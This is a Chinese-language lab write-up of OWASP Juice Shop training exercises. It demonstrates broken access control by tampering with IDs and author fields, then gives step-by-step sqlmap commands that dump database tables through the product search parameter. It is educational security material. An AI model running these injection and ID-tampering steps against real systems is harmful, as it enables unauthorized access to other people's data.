# 第六章：安全评估实战

## 实验一：OWASP Juice Shop 实战 - Broken Access Control

### 步骤一：查看其他用户的购物篮
* 先尝试使用正常的购物篮功能
    * 需要在登录完成之后才能使用购物车功能
    * 尝试捕获相关网络流量
* 查看网络请求中，有哪些用户传递的参数，使得当前用户可以查看自己的购物车。
![alt text](pics/1.png)
* 因此可以尝试修改 ID 为其他数字，看是否能够访问到其他的用户购物车信息。
![alt text](pics/2.png)
![alt text](pics/3.png)

### 步骤二：以其他用户身份发布产品评论
* 相同的思路，需要先尝试使用正常的产品评论的功能。
    * 在以下请求中，我们发现 /rest/products/24/reviews 路径下的 PUT 请求，可以发布产品评论。
    * 其中 24 可能为产品 ID，payload 中 author 字段可能为标识用户的邮箱。message 为评论的消息。
![alt text](pics/4.png)
* 因此，可以尝试修改 author 字段，看是否能够以其他用户身份发布产品评论。
    * 例如，以 admin 用户身份发布评论：
![alt text](pics/5.png)
![alt text](pics/6.png)

### 步骤三：以其他用户的名义发表一些反馈
* 尝试以jim的名义发表反馈
![alt text](pics/7.png)

### 步骤四：将其他产品放入另一个用户的购物篮
![alt text](pics/8.png)

## 实验二：订购圣诞特别惊喜礼盒！（Christmas Special）

### 步骤一：尝试发现查找商品信息的接口
* 通过抓包，我们发现查询商品信息的接口是 /rest/products/search?q=
    * 思考该接口是否存在 SQL 注入？
![alt text](pics/9.png)

### 步骤二：尝试使用 sqlmap 进行注入
1. 将原始的查询请求存储为 123.txt，使⽤ sqlmap 默认参数对⽬标进⾏扫描，发现参数 q 存在 SQL 注⼊。
`sqlmap -r 123.txt --level 2 -p "q"`
![alt text](pics/10.png)
2. 进一步使用 sqlmap 搜集更多结果。尝试注⼊数据库名，发现结果中提示可以直接注⼊表
`sqlmap -r 123.txt --level 2 -p "q" --dbms='sqlite' --dbs`
![alt text](pics/11.png)
3. 尝试注⼊表名，恢复出来 20 张表的表名
`sqlmap -r 123.txt --level 2 -p "q" --dbms='sqlite' --tables --threads 5`
![alt text](pics/12.png)
4. 尝试恢复 Products 表中信息.
`sqlmap -r 123.txt --level 2 -p "q" --dbms='sqlite' -T Products --columns --no-cast --threads 5`
![alt text](pics/13.png)
5. 尝试恢复 Products 表中的指定列，发现⽬标商品(Christmas Super-Surprise-Box)！
`sqlmap -r 123.txt --level 2 -p "q" --dbms='sqlite' -T Products -C id,name --dump --no-cast --threads 10`
![alt text](pics/14.png)

### 步骤三：将圣诞特别惊喜礼盒加入购物车
* 将商品添加到购物车时进行抓包，将商品ID改为10，成功将圣诞特别惊喜礼盒加入购物车。
![alt text](pics/15.png)
